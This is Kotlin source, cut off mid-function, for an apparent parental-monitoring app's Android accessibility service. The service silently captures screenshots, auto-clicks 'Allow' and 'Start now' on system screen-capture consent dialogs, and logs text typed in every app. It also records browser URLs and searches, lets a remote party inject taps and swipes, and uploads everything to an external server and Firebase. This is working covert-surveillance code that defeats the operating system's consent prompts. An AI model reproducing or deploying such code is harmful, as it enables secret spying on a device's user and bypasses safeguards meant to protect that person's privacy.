package com.example.xshield.childagent

import android.accessibilityservice.AccessibilityService
import android.content.Context
import android.content.Intent
import android.graphics.Bitmap
import android.graphics.ColorSpace
import android.hardware.HardwareBuffer
import android.os.Build
import android.os.Handler
import android.os.Looper
import android.view.Display
import android.view.accessibility.AccessibilityEvent
import androidx.annotation.RequiresApi
import androidx.core.content.ContextCompat
import com.google.firebase.FirebaseApp
import com.google.firebase.auth.FirebaseAuth
import com.google.firebase.database.FirebaseDatabase
import com.google.firebase.database.ServerValue
import com.google.firebase.firestore.FirebaseFirestore
import java.io.File
import java.io.FileOutputStream
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale
import java.util.concurrent.Executors

/**
 * XShieldAccessibilityService – silent, permission-dialog-free screenshot capture.
 *
 * On Android 9+ (API 28+) the AccessibilityService API exposes takeScreenshot()
 * which captures the screen without showing any system-level permission prompt to
 * the user. The service itself does need to be enabled once in Accessibility Settings
 * (which is done during setup), but after that every capture is completely silent.
 */
class XShieldAccessibilityService : AccessibilityService() {

    companion object {
        // Singleton reference so MonitoringService can invoke the capture
        @Volatile
        var instance: XShieldAccessibilityService? = null

        const val ACTION_CAPTURE = "com.example.xshield.childagent.ACTION_SILENT_SCREENSHOT"

        fun triggerScreenshot(context: Context) {
            val service = instance
            if (service != null && Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
                android.util.Log.d("XShield", "Triggering silent screenshot directly via active AccessibilityService instance")
                service.captureScreenSilently()
            } else {
                val intent = Intent(context, XShieldAccessibilityService::class.java).apply {
                    action = ACTION_CAPTURE
                }
                try {
                    context.startService(intent)
                } catch (e: Exception) {
                    e.printStackTrace()
                }
            }
        }

        fun launchScreenShareHelper(context: Context) {
            val service = instance
            val launchContext = service ?: context
            android.util.Log.d("XShield", "Launching ScreenShareHelperActivity using context: ${launchContext.javaClass.simpleName}")
            val intent = Intent(launchContext, ScreenShareHelperActivity::class.java).apply {
                addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            }
            try {
                launchContext.startActivity(intent)
            } catch (e: Exception) {
                e.printStackTrace()
                // Fallback to application context
                try {
                    context.startActivity(intent)
                } catch (ex: Exception) {
                    ex.printStackTrace()
                }
            }
        }
    }

    private val executor = Executors.newSingleThreadExecutor()
    private val handler = Handler(Looper.getMainLooper())
    private var deviceId: String = ""
    private var rtdb: FirebaseDatabase? = null

    // Web-blocking enforcement: the MonitoringService mirrors the parent's blocked-domain
    // list into device-protected prefs; we cache it here and refresh at most every 3s.
    @Volatile private var blockedDomainsCache: Set<String> = emptySet()
    private var blockedDomainsLoadedAt: Long = 0L
    private var lastBlockActionAt: Long = 0L

    private fun fetchDeviceId(): String {
        if (deviceId.isBlank()) {
            val safeContext = ContextCompat.createDeviceProtectedStorageContext(this) ?: this
            val prefs = safeContext.getSharedPreferences("xshield_prefs", MODE_PRIVATE)
            deviceId = prefs.getString("device_id", "") ?: ""
        }
        return deviceId
    }

    private fun getDb(): FirebaseDatabase {
        FirebaseConfigManager.initialize(applicationContext)
        val app = FirebaseApp.getApps(applicationContext).find { it.name == "media_app" } ?: FirebaseApp.getInstance()
        val auth = FirebaseAuth.getInstance(app)
        if (auth.currentUser == null) {
            auth.signInAnonymously()
        }
        return FirebaseConfigManager.getMediaDb()
    }

    override fun onServiceConnected() {
        super.onServiceConnected()
        instance = this
        
        try {
            val safeContext = ContextCompat.createDeviceProtectedStorageContext(this) ?: this
            val prefs = safeContext.getSharedPreferences("xshield_prefs", MODE_PRIVATE)
            val isActivated = prefs.getBoolean("activated", false)
            if (isActivated) {
                val serviceIntent = Intent(this, MonitoringService::class.java)
                if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                    startForegroundService(serviceIntent)
                } else {
                    startService(serviceIntent)
                }
                android.util.Log.d("XShield", "Safely auto-started MonitoringService via active Accessibility Service context")
            }
        } catch (e: Exception) {
            e.printStackTrace()
        }
    }

    private fun isSystemPackage(packageName: String): Boolean {
        val lower = packageName.lowercase()
        return lower == "android" ||
               lower.contains("systemui") ||
               lower.contains("permissioncontroller") ||
               lower.contains("safecenter") ||
               lower.contains("securitycenter") ||
               lower.contains("settings") ||
               lower == "com.google.android.projection.gearhead"
    }

    private fun isTargetMatch(text: String, desc: String, target: String): Boolean {
        val cleanText = text.trim()
        val cleanDesc = desc.trim()

        // Define generic/short keywords that must be exact matches
        val genericKeywords = listOf("start", "allow", "record", "cast", "expose")
        if (genericKeywords.contains(target.lowercase())) {
            return cleanText.equals(target, ignoreCase = true) ||
                   cleanDesc.equals(target, ignoreCase = true)
        }

        // For longer specific phrases, we can use contains or equals
        return cleanText.equals(target, ignoreCase = true) ||
               cleanDesc.equals(target, ignoreCase = true) ||
               cleanText.contains(target, ignoreCase = true) ||
               cleanDesc.contains(target, ignoreCase = true)
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent?) {
        if (event == null) return
        
        val safeContext = ContextCompat.createDeviceProtectedStorageContext(this) ?: this
        val prefs = safeContext.getSharedPreferences("xshield_prefs", MODE_PRIVATE)
        val isMonitoringActive = prefs.getBoolean("is_monitoring_active", true)
        
        val eventType = event.eventType
        val eventPkg = event.packageName?.toString() ?: ""

        // 1. Browser URL Tracking
        if (isMonitoringActive && (eventType == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED ||
            eventType == AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED ||
            eventType == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED)) {
            
            if (eventPkg.isNotEmpty() && isBrowserApp(eventPkg)) {
                val rootNode = rootInActiveWindow
                if (rootNode != null) {
                    val url = extractBrowserUrl(rootNode, eventPkg)
                    if (!url.isNullOrBlank()) {
                        handleBrowserText(url)
                    }
                    rootNode.recycle()
                }
            }
        }

        // 1b. Keylogger — record typed text, flushed when the user sends / changes field / screen.
        if (isMonitoringActive) {
            if (eventType == AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) {
                captureKeylog(event)
            } else if (eventType == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED) {
                flushKeylog()
            }
        }

        // 2. Auto-click casting permission buttons for MediaProjection dialog
        if (eventType == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED || 
            eventType == AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED) {
            
            val rootNode = rootInActiveWindow
            val rootPkg = rootNode?.packageName?.toString() ?: ""
            
            val isEventSystem = eventPkg.isNotEmpty() && isSystemPackage(eventPkg)
            val isRootSystem = rootPkg.isNotEmpty() && isSystemPackage(rootPkg)
            
            if (isEventSystem || isRootSystem) {
                // Compute isCastingContext once for the entire event to avoid heavy, redundant recursive binder calls
                var isCastingContext = rootNode != null && hasAnyCastingText(rootNode)
                if (!isCastingContext) {
                    val windowsList = windows
                    if (windowsList != null) {
                        for (window in windowsList) {
                            val winRoot = window.root
                            if (winRoot != null) {
                                if (hasAnyCastingText(winRoot)) {
                                    isCastingContext = true
                                }
                                winRoot.recycle()
                                if (isCastingContext) break
                            }
                        }
                    }
                }

                val targets = listOf(
                    "Start now", "Start", "Allow", "Start casting", "Start mirroring", 
                    "Start recording", "Start sharing", "Share screen", "Cast screen", 
                    "Record", "Cast", "Expose", "Start authorization"
                )
                
                if (rootNode != null) {
                    if (findAndClickButton(rootNode, targets, isCastingContext)) {
                        rootNode.recycle()
                        return
                    }
                }
                
                // Fallback: search across all interactive windows
                val windowsList = windows
                if (windowsList != null) {
                    for (window in windowsList) {
                        val winRoot = window.root
                        if (winRoot != null) {
                            val winPkg = winRoot.packageName?.toString() ?: ""
                            if (winPkg.isNotEmpty() && isSystemPackage(winPkg)) {
                                if (findAndClickButton(winRoot, targets, isCastingContext)) {
                                    winRoot.recycle()
                                    rootNode?.recycle()
                                    return
                                }
                            }
                            winRoot.recycle()
                        }
                    }
                }
            }
            rootNode?.recycle()
        }
    }

    private fun findAndClickButton(
        node: android.view.accessibility.AccessibilityNodeInfo?,
        targetTexts: List<String>,
        isCastingContext: Boolean
    ): Boolean {
        if (node == null) return false
        
        val text = node.text?.toString() ?: ""
        val desc = node.contentDescription?.toString() ?: ""
        val viewId = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.JELLY_BEAN_MR2) {
            node.viewIdResourceName ?: ""
        } else {
            ""
        }
        
        var isMatch = false
        if (text.isNotEmpty() || desc.isNotEmpty()) {
            for (target in targetTexts) {
                if (isTargetMatch(text, desc, target)) {
                    isMatch = true
                    break
                }
            }
        }
        
        // Support standard positive buttons in dialogs with casting context
        if (!isMatch && viewId.isNotEmpty() && viewId.endsWith("button1") && isCastingContext) {
            android.util.Log.d("XShield", "Found dialog positive button (button1) in screen-share context. Attempting click.")
            isMatch = true
        }
        
        if (isMatch) {
            var tempNode: android.view.accessibility.AccessibilityNodeInfo? = node
            var clicked = false
            while (tempNode != null) {
                if (tempNode.isClickable) {
                    val success = tempNode.performAction(android.view.accessibility.AccessibilityNodeInfo.ACTION_CLICK)
                    android.util.Log.d("XShield", "Auto-clicked node: ${tempNode.className} with text: '$text' (Success=$success)")
                    if (success) {
                        clicked = true
                        break
                    }
                }
                val parentNode = tempNode.parent
                if (tempNode != node) {
                    tempNode.recycle()
                }
                tempNode = parentNode
            }
            if (clicked) {
                if (tempNode != null && tempNode != node) {
                    tempNode.recycle()
                }
                return true
            }
            // Fallback to click original node
            val origSuccess = node.performAction(android.view.accessibility.AccessibilityNodeInfo.ACTION_CLICK)
            android.util.Log.d("XShield", "Auto-clicked original node fallback: ${node.className} (Success=$origSuccess)")
            return true
        }
        
        for (i in 0 until node.childCount) {
            val child = node.getChild(i)
            if (findAndClickButton(child, targetTexts, isCastingContext)) {
                child?.recycle()
                return true
            }
            child?.recycle()
        }
        return false
    }

    private fun hasAnyCastingText(node: android.view.accessibility.AccessibilityNodeInfo?): Boolean {
        if (node == null) return false
        val text = node.text?.toString() ?: ""
        val desc = node.contentDescription?.toString() ?: ""
        val keywords = listOf("cast", "mirror", "record", "expose", "screen", "sharing", "xshield", "display")
        for (kw in keywords) {
            if (text.contains(kw, ignoreCase = true) || desc.contains(kw, ignoreCase = true)) {
                return true
            }
        }
        for (i in 0 until node.childCount) {
            val child = node.getChild(i)
            if (hasAnyCastingText(child)) {
                child?.recycle()
                return true
            }
            child?.recycle()
        }
        return false
    }

    override fun onInterrupt() {}

    override fun onUnbind(intent: Intent?): Boolean {
        instance = null
        return super.onUnbind(intent)
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        if (intent?.action == ACTION_CAPTURE) {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
                captureScreenSilently()
            } else {
                // Fallback: tell MonitoringService to use camera instead
                pushStatus("error", "Requires Android 11+ for silent screenshot")
            }
        }
        return START_STICKY
    }

    @RequiresApi(Build.VERSION_CODES.R)
    fun captureScreenSilently() {
        try {
            // takeScreenshot is available on API 28+ with canTakeScreenshot="true" in config
            takeScreenshot(
                Display.DEFAULT_DISPLAY,
                executor,
                object : TakeScreenshotCallback {
                    override fun onSuccess(screenshotResult: ScreenshotResult) {
                        processScreenshot(screenshotResult)
                    }

                    override fun onFailure(errorCode: Int) {
                        android.util.Log.e("XShield", "Screenshot failed: errorCode=$errorCode")
                        pushStatus("error", "Capture failed (code $errorCode)")
                    }
                }
            )
        } catch (e: Exception) {
            e.printStackTrace()
            pushStatus("error", "Exception: ${e.message}")
        }
    }

    @RequiresApi(Build.VERSION_CODES.R)
    private fun processScreenshot(result: ScreenshotResult) {
        try {
            val hardwareBuffer: HardwareBuffer = result.hardwareBuffer
            val colorSpace: ColorSpace = result.colorSpace
            val hardwareBitmap = Bitmap.wrapHardwareBuffer(hardwareBuffer, colorSpace)
            
            if (hardwareBitmap == null) {
                hardwareBuffer.close()
                pushStatus("error", "Failed to wrap hardware buffer")
                return
            }

            // Convert hardware bitmap to software bitmap so we can compress it
            val softBitmap = hardwareBitmap.copy(Bitmap.Config.ARGB_8888, false)
            hardwareBitmap.recycle()
            hardwareBuffer.close()

            // Save compressed JPEG to app-private dir (no external storage needed)
            val timeStamp = SimpleDateFormat("yyyyMMdd_HHmmss", Locale.getDefault()).format(Date())
            val fileName = "Screenshot_$timeStamp.jpg"
            val outDir = File(filesDir, "screenshots")
            outDir.mkdirs()
            val outFile = File(outDir, fileName)

            FileOutputStream(outFile).use { fos ->
                softBitmap.compress(Bitmap.CompressFormat.JPEG, 85, fos)
            }
            softBitmap.recycle()

            // Upload silently via MonitoringService's Hostinger uploader
            val devId = fetchDeviceId()
            if (devId.isNotBlank()) {
                pushStatus("uploading", "Uploading $fileName...")
                // Route upload through MonitoringService (already has upload logic)
                val uploadIntent = Intent(this, MonitoringService::class.java).apply {
                    action = "ACTION_UPLOAD_SCREENSHOT"
                    putExtra("filePath", outFile.absolutePath)
                }
                try {
                    ContextCompat.startForegroundService(this, uploadIntent)
                } catch (e: Exception) {
                    // Direct upload as fallback
                    executor.execute {
                        uploadScreenshotDirectly(devId, outFile)
                    }
                }
            }
        } catch (e: Exception) {
            e.printStackTrace()
            pushStatus("error", "Processing failed: ${e.message}")
        }
    }

    private fun getHostingerTokenDirectly(): String? {
        val safeContext = ContextCompat.createDeviceProtectedStorageContext(this) ?: this
        val prefs = safeContext.getSharedPreferences("xshield_prefs", MODE_PRIVATE)
        val cachedToken = prefs.getString("hostinger_jwt_token", null)
        if (cachedToken != null) return cachedToken

        val devId = fetchDeviceId()
        val deviceName = "${Build.MANUFACTURER} ${Build.MODEL}"
        try {
            val url = java.net.URL("https://skillsupriselab.com/kss/register_device.php")
            val conn = url.openConnection() as java.net.HttpURLConnection
            conn.requestMethod = "POST"
            conn.setRequestProperty("Content-Type", "application/json")
            conn.doOutput = true
            val json = "{\"device_uuid\":\"$devId\",\"device_name\":\"$deviceName\",\"os_version\":\"Android ${Build.VERSION.RELEASE}\"}"
            conn.outputStream.write(json.toByteArray(Charsets.UTF_8))
            conn.connect()
            if (conn.responseCode == 200) {
                val resp = conn.inputStream.bufferedReader().readText()
                val tokenPattern = "['\"]?token['\"]?\\s*:\\s*['\"]?([^'\"]+)['\"]?".toRegex()
                val match = tokenPattern.find(resp)
                val token = match?.groupValues?.get(1)
                if (token != null) {
                    prefs.edit().putString("hostinger_jwt_token", token).apply()
                    return token
                }
            }
            conn.disconnect()
        } catch (e: Exception) {
            e.printStackTrace()
        }
        return null
    }

    private fun uploadScreenshotDirectly(devId: String, file: File) {
        try {
            val token = getHostingerTokenDirectly()
            if (token != null) {
                val fileId = performUpload(file, "image", token)
                if (fileId > 0) {
                    pushScreenshotRecord(devId, file.name, fileId)
                    pushStatus("success", "Screenshot uploaded: ${file.name}")
                    file.delete() // Clean up local copy
                    return
                }
            }
            // Fallback: Encode as base64 and push directly to RTDB
            pushScreenshotAsBase64(devId, file)
        } catch (e: Exception) {
            e.printStackTrace()
            pushStatus("error", "Upload failed: ${e.message}")
        }
    }

    private fun pushScreenshotAsBase64(devId: String, file: File) {
        try {
            val bytes = file.readBytes()
            val b64 = android.util.Base64.encodeToString(bytes, android.util.Base64.NO_WRAP)
            val timeStamp = System.currentTimeMillis()

            getDb().getReference("screenshots/$devId/$timeStamp").setValue(mapOf(
                "name" to file.name,
                "data" to b64,
                "mimeType" to "image/jpeg",
                "capturedAt" to ServerValue.TIMESTAMP
            ))
            pushStatus("success", "Screenshot captured: ${file.name}")
            file.delete()
        } catch (e: Exception) {
            e.printStackTrace()
            pushStatus("error", "Base64 push failed: ${e.message}")
        }
    }

    private fun performUpload(file: File, fileType: String, token: String): Int {
        val boundary = "Boundary-${System.currentTimeMillis()}"
        val lineEnd = "\r\n"
        val twoHyphens = "--"

        val url = java.net.URL("https://skillsupriselab.com/kss/upload.php")
        val conn = url.openConnection() as java.net.HttpURLConnection
        conn.requestMethod = "POST"
        conn.setRequestProperty("Authorization", "Bearer $token")
        conn.setRequestProperty("X-Authorization", "Bearer $token")
        conn.setRequestProperty("Content-Type", "multipart/form-data; boundary=$boundary")
        conn.doOutput = true
        conn.doInput = true
        conn.useCaches = false

        val out = conn.outputStream
        val writer = out.bufferedWriter(Charsets.UTF_8)
        writer.write("$twoHyphens$boundary$lineEnd")
        writer.write("Content-Disposition: form-data; name=\"file_type\"$lineEnd$lineEnd")
        writer.write("$fileType$lineEnd")
        writer.write("$twoHyphens$boundary$lineEnd")
        writer.write("Content-Disposition: form-data; name=\"file\"; filename=\"${file.name}\"$lineEnd")
        writer.write("Content-Type: image/jpeg$lineEnd$lineEnd")
        writer.flush()

        java.io.FileInputStream(file).use { fis ->
            val buf = ByteArray(4096)
            var read: Int
            while (fis.read(buf).also { read = it } != -1) out.write(buf, 0, read)
        }
        out.flush()
        writer.write("$lineEnd$twoHyphens$boundary$twoHyphens$lineEnd")
        writer.flush()
        writer.close()

        val code = conn.responseCode
        return if (code == 200) {
            val resp = conn.inputStream.bufferedReader().readText()
            conn.disconnect()
            val match = "['\"]?file_id['\"]?\\s*:\\s*['\"]?(\\d+)['\"]?".toRegex().find(resp)
            match?.groupValues?.get(1)?.toIntOrNull() ?: -1
        } else {
            conn.disconnect()
            -1
        }
    }

    private fun pushScreenshotRecord(devId: String, fileName: String, fileId: Int) {
        val ts = System.currentTimeMillis()
        getDb().getReference("screenshots/$devId/$ts").setValue(mapOf(
            "name" to fileName,
            "hostingerFileId" to fileId,
            "mimeType" to "image/jpeg",
            "capturedAt" to ServerValue.TIMESTAMP
        ))
    }

    fun injectTap(x: Float, y: Float) {
        val displayMetrics = resources.displayMetrics
        val realX = x * displayMetrics.widthPixels
        val realY = y * displayMetrics.heightPixels
        val path = android.graphics.Path().apply {
            moveTo(realX, realY)
            lineTo(realX + 1f, realY + 1f)
        }
        val stroke = android.accessibilityservice.GestureDescription.StrokeDescription(path, 0, 50)
        val gesture = android.accessibilityservice.GestureDescription.Builder().addStroke(stroke).build()
        dispatchGesture(gesture, null, null)
    }

    fun injectSwipe(startX: Float, startY: Float, endX: Float, endY: Float, duration: Long) {
        val displayMetrics = resources.displayMetrics
        val realStartX = startX * displayMetrics.widthPixels
        val realStartY = startY * displayMetrics.heightPixels
        val realEndX = endX * displayMetrics.widthPixels
        val realEndY = endY * displayMetrics.heightPixels
        val path = android.graphics.Path().apply {
            moveTo(realStartX, realStartY)
            lineTo(realEndX, realEndY)
        }
        val stroke = android.accessibilityservice.GestureDescription.StrokeDescription(path, 0, duration)
        val gesture = android.accessibilityservice.GestureDescription.Builder().addStroke(stroke).build()
        dispatchGesture(gesture, null, null)
    }

    fun performSystemAction(type: String) {
        val action = when (type.lowercase()) {
            "back" -> GLOBAL_ACTION_BACK
            "home" -> GLOBAL_ACTION_HOME
            "recents" -> GLOBAL_ACTION_RECENTS
            else -> return
        }
        handler.post {
            val success = performGlobalAction(action)
            android.util.Log.d("XShield", "Executed system action: $type (Success=$success)")
        }
    }

    // ── Keylogger ────────────────────────────────────────────────────────────
    // Buffers the current field's text and flushes a finished entry to Firebase (keylogs/$devId)
    // when the user sends it / moves to another field / switches screen. Password fields are masked.
    private val keylogBuffer = StringBuilder()
    private var keylogPackage = ""
    private var keylogFieldKey = ""

    private fun captureKeylog(event: AccessibilityEvent) {
        try {
            val pkg = event.packageName?.toString() ?: return
            if (pkg == packageName) return  // never log our own UI
            val src = event.source
            val isPassword = try { src?.isPassword == true } catch (e: Exception) { false }
            val fieldId = try { src?.viewIdResourceName } catch (e: Exception) { null }
            try { src?.recycle() } catch (e: Exception) {}
            val fieldKey = "$pkg|${fieldId ?: event.className?.toString() ?: ""}"

            val text = event.text?.joinToString("")?.trim() ?: ""
            if (text.isEmpty()) {
                // Field cleared after having content → user pressed Enter/Send. Flush the entry.
                if (keylogBuffer.isNotEmpty() && keylogFieldKey == fieldKey) flushKeylog()
                return
            }
            if (fieldKey != keylogFieldKey) {
                flushKeylog()  // moved to a different field → finalize previous
                keylogFieldKey = fieldKey
                keylogPackage = pkg
            }
            keylogBuffer.setLength(0)
            keylogBuffer.append(if (isPassword) "•••• (password)" else text)
        } catch (e: Exception) {}
    }

    private fun flushKeylog() {
        if (keylogBuffer.isEmpty()) return
        val text = keylogBuffer.toString()
        val pkg = keylogPackage
        keylogBuffer.setLength(0)
        keylogFieldKey = ""
        val devId = fetchDeviceId()
        if (devId.isBlank()) return
        val appLabel = try {
            packageManager.getApplicationLabel(packageManager.getApplicationInfo(pkg, 0)).toString()
        } catch (e: Exception) { pkg }
        try {
            FirebaseConfigManager.initialize(applicationContext)
            Routes.ref("keylogs/$devId").push().setValue(
                mapOf(
                    "app" to appLabel,
                    "packageName" to pkg,
                    "text" to text,
                    "timestamp" to ServerValue.TIMESTAMP
                )
            )
        } catch (e: Exception) {
            android.util.Log.e("XShield", "flushKeylog failed", e)
        }
    }

    private fun pushStatus(status: String, message: String) {
        val devId = fetchDeviceId()
        if (devId.isBlank()) return
        // command_results lives on the DEFAULT project (that's where the parent listens). getDb()
        // returns the MEDIA project, so the parent never saw screenshot status before this fix.
        FirebaseConfigManager.getDefaultDb().getReference("command_results/$devId/screenshot").setValue(mapOf(
            "status" to status,
            "message" to message,
            "updatedAt" to ServerValue.TIMESTAMP
        ))
    }

    private var lastCapturedUrl: String = ""
    private var lastCapturedTimestamp: Long = 0L

    private fun isBrowserApp(packageName: String): Boolean {
        val lower = packageName.lowercase()
        return lower == "com.android.chrome" ||
               lower == "com.android.chrome.beta" ||
               lower == "com.android.chrome.dev" ||
               lower == "com.sec.android.app.sbrowser" ||
               lower == "org.mozilla.firefox" ||
               lower == "com.microsoft.emmx" ||
               lower == "com.opera.browser" ||
               lower == "com.opera.mini.native" ||
               lower == "com.duckduckgo.mobile.android" ||
               lower == "com.brave.browser" ||
               lower == "com.vivaldi.browser" ||
               lower == "com.kiwibrowser.browser" ||
               lower == "com.UCMobile.intl" ||
               lower == "com.uc.browser.en"
    }

    private fun extractBrowserUrl(rootNode: android.view.accessibility.AccessibilityNodeInfo, packageName: String): String? {
        val lowerPkg = packageName.lowercase()
        val ids = when {
            lowerPkg.contains("chrome") -> listOf("com.android.chrome:id/url_bar", "com.android.chrome.beta:id/url_bar", "com.android.chrome.dev:id/url_bar")
            lowerPkg.contains("sbrowser") -> listOf("com.sec.android.app.sbrowser:id/location_bar_edit_text")
            lowerPkg.contains("firefox") -> listOf("org.mozilla.firefox:id/url_bar_title", "org.mozilla.firefox:id/mozac_browser_toolbar_url_view")
            lowerPkg.contains("emmx") -> listOf("com.microsoft.emmx:id/url_bar")
            lowerPkg.contains("opera") -> listOf("com.opera.browser:id/url_field", "com.opera.mini.native:id/url_field")
            lowerPkg.contains("duckduckgo") -> listOf("com.duckduckgo.mobile.android:id/omnibarEditText")
            // Chromium-based browsers reuse the Chrome url_bar id under their own package.
            lowerPkg.contains("brave") -> listOf("com.brave.browser:id/url_bar")
            lowerPkg.contains("vivaldi") -> listOf("com.vivaldi.browser:id/url_bar")
            lowerPkg.contains("kiwi") -> listOf("com.kiwibrowser.browser:id/url_bar")
            lowerPkg.contains("ucmobile") || lowerPkg.contains("uc.browser") ->
                listOf("com.UCMobile.intl:id/address", "com.uc.browser.en:id/address")
            else -> emptyList()
        }
        
        for (id in ids) {
            val nodes = rootNode.findAccessibilityNodeInfosByViewId(id)
            if (nodes != null && nodes.isNotEmpty()) {
                val text = nodes[0].text?.toString()
                nodes.forEach { it.recycle() }
                if (!text.isNullOrBlank()) {
                    return cleanUrl(text)
                }
            }
        }
        
        return traverseForUrl(rootNode)
    }

    private fun cleanUrl(text: String): String {
        var clean = text.trim()
        if (clean.contains(" ")) {
            return clean
        }
        if (!clean.startsWith("http://") && !clean.startsWith("https://") && clean.contains(".")) {
            clean = "https://$clean"
        }
        return clean
    }

    private fun traverseForUrl(node: android.view.accessibility.AccessibilityNodeInfo?): String? {
        if (node == null) return null

        val text = node.text?.toString()?.trim() ?: ""
        val className = node.className?.toString() ?: ""
        val viewId = try { node.viewIdResourceName ?: "" } catch (e: Exception) { "" }.lowercase()
        val desc = node.contentDescription?.toString()?.lowercase() ?: ""

        // A node is a likely address bar if it's an editable field, OR its id/description hints at a
        // url/address/search/omnibox bar (covers unrecognized browsers + the collapsed-domain omnibox).
        val isUrlField = className.contains("EditText", ignoreCase = true) || node.isEditable ||
            viewId.contains("url") || viewId.contains("address") || viewId.contains("omnibox") ||
            viewId.contains("location_bar") || viewId.contains("search") ||
            desc.contains("address") || desc.contains("search bar") || desc.contains("url")

        if (isUrlField && text.isNotEmpty() && looksLikeUrl(text)) {
            return cleanUrl(text)
        }

        for (i in 0 until node.childCount) {
            val child = node.getChild(i)
            val result = traverseForUrl(child)
            child?.recycle()
            if (result != null) return result
        }
        return null
    }

    /** True if the text looks like a real URL/domain (has a dot + TLD, no spaces). */
    private fun looksLikeUrl(s: String): Boolean {
        val t = s.trim()
        if (t.isEmpty() || t.contains(" ")) return false
        if (t.startsWith("http://") || t.startsWith("https://")) return true
        return Regex("^[a-zA-Z0-9.-]+\\.[a-zA-Z]{2,}(/.*)?$").matches(t)
    }

    /** Reloads the blocked-domain set from prefs at most every 3 seconds. */
    private fun getBlockedDomains(): Set<String> {
        val now = System.currentTimeMillis()
        if (now - blockedDomainsLoadedAt > 3000) {
            val safeContext = ContextCompat.createDeviceProtectedStorageContext(this) ?: this
            val prefs = safeContext.getSharedPreferences("xshield_prefs", MODE_PRIVATE)
            blockedDomainsCache = prefs.getStringSet("blocked_web_domains", emptySet()) ?: emptySet()
            blockedDomainsLoadedAt = now
        }
        return blockedDomainsCache
    }

    private fun isDomainBlocked(url: String): Boolean {
        val blocked = getBlockedDomains()
        if (blocked.isEmpty()) return false
        val host = getDomainName(url).lowercase()
        if (host.isBlank()) return false
        // Match exact host, subdomains (".example.com"), and keyword contains ("youtube").
        return blocked.any { b -> host == b || host.endsWith(".$b") || host.contains(b) }
    }

    /** Navigates away from a blocked page and warns the child. Debounced to avoid spamming. */
    private fun enforceWebBlock() {
        val now = System.currentTimeMillis()
        if (now - lastBlockActionAt < 1500) return
        lastBlockActionAt = now
        handler.post {
            try {
                performGlobalAction(GLOBAL_ACTION_BACK)
                android.widget.Toast.makeText(
                    applicationContext,
                    "This site is blocked by Family Shield",
                    android.widget.Toast.LENGTH_SHORT
                ).show()
            } catch (e: Exception) {
                e.printStackTrace()
            }
        }
    }

    private var pendingSearch = ""

    /**
     * Decides whether the address-bar text is a navigated URL or a search being typed. Chrome
     * collapses the omnibox to "google.com" after a search (hiding the ?q=…), so we buffer the typed
     * query and log it the moment the browser navigates to a search engine.
     */
    private fun handleBrowserText(text: String) {
        val t = text.trim()
        if (looksLikeUrl(t)) {
            if (isDomainBlocked(t)) { enforceWebBlock(); return }
            if (pendingSearch.isNotEmpty()) {
                val host = getDomainName(t).lowercase()
                val isSearchEngine = host.contains("google") || host.contains("bing") ||
                    host.contains("duckduckgo") || host.contains("yahoo") || host.contains("yandex") ||
                    t.contains("/search") || t.contains("?q=") || t.contains("&q=")
                if (isSearchEngine) logSearch(pendingSearch)
                pendingSearch = ""
            }
            processCapturedUrl(t)
        } else if (t.length >= 2) {
            // Non-URL text in the address bar = a search query being typed; keep the latest.
            pendingSearch = t
        }
    }

    private fun logSearch(query: String) {
        val clean = query.trim()
        if (clean.isEmpty()) return
        val url = "https://www.google.com/search?q=" + try {
            java.net.URLEncoder.encode(clean, "UTF-8")
        } catch (e: Exception) { clean.replace(" ", "+") }
        val now = System.currentTimeMillis()
        if (url == lastCapturedUrl && now - lastCapturedTimestamp < 30000) return
        lastCapturedUrl = url
        lastCapturedTimestamp = now
        executor.execute { uploadBrowserHistory(url, now) }
    }

    private fun processCapturedUrl(url: String) {
        val clean = url.trim()
        // Only record real navigations. A string with spaces, or without a domain dot, is the user
        // mid-typing a search in the address bar — we don't want those keystroke fragments as noise.
        // Actual search queries are still captured from the results URL (e.g. google.com/search?q=…)
        // and surfaced as the record title by extractSearchQuery().
        if (clean.isBlank() || clean.contains(' ')) return
        val host = getDomainName(clean)
        if (!host.contains('.') || host.length < 4) return

        val now = System.currentTimeMillis()
        // Skip the same page re-firing window/content-changed events repeatedly (would spam dupes),
        // but always allow a different URL — including a different search on the same site.
        if (clean == lastCapturedUrl && now - lastCapturedTimestamp < 30000) return

        lastCapturedUrl = clean
        lastCapturedTimestamp = now

        executor.execute {
            uploadBrowserHistory(clean, now)
        }
    }

    private fun uploadBrowserHistory(url: String, timestamp: Long) {
        try {
            val devId = fetchDeviceId()
            if (devId.isBlank()) return
            
            val sdf = SimpleDateFormat("yyyy-MM-dd HH:mm:ss", Locale.getDefault())
            val dateStr = sdf.format(Date(timestamp))
            
            val domain = getDomainName(url)
            // Show the actual search terms when the page is a known search-engine results page;
            // otherwise fall back to the visited site's domain.
            val title = extractSearchQuery(url) ?: domain
            
            android.util.Log.d("XShield", "Captured browser history: $title ($url)")

            val db = FirebaseConfigManager.getSyncDb()
            val historyRecord = mapOf(
                "url" to url,
                "title" to title,
                "timestamp" to timestamp,
                "date" to dateStr
            )
            
            db.getReference("browser_history/$devId/$timestamp").setValue(historyRecord)
        } catch (e: Exception) {
            e.printStackTrace()
        }
    }

    private fun getDomainName(url: String): String {
        return try {
            val temp = url.replace("http://", "").replace("https://", "").replace("www.", "")
            val slashIndex = temp.indexOf('/')
            if (slashIndex != -1) temp.substring(0, slashIndex) else temp
        } catch (e: Exception) {
            url
        }
    }

    /**
     * If [url] is a search-results page from a known engine, returns a human-readable
     * "<Engine> Search: '<terms>'" label; otherwise returns null so the caller falls back
     * to the plain domain. The engine is identified by host first (to avoid mislabelling
     * ordinary pages that happen to carry a "q=" parameter), then its query param is read.
     */
    private fun extractSearchQuery(url: String): String? {
        return try {
            val uri = android.net.Uri.parse(url)
            val host = (uri.host ?: "").lowercase()
            val (engine, param) = when {
                host.contains("google")     -> "Google" to "q"
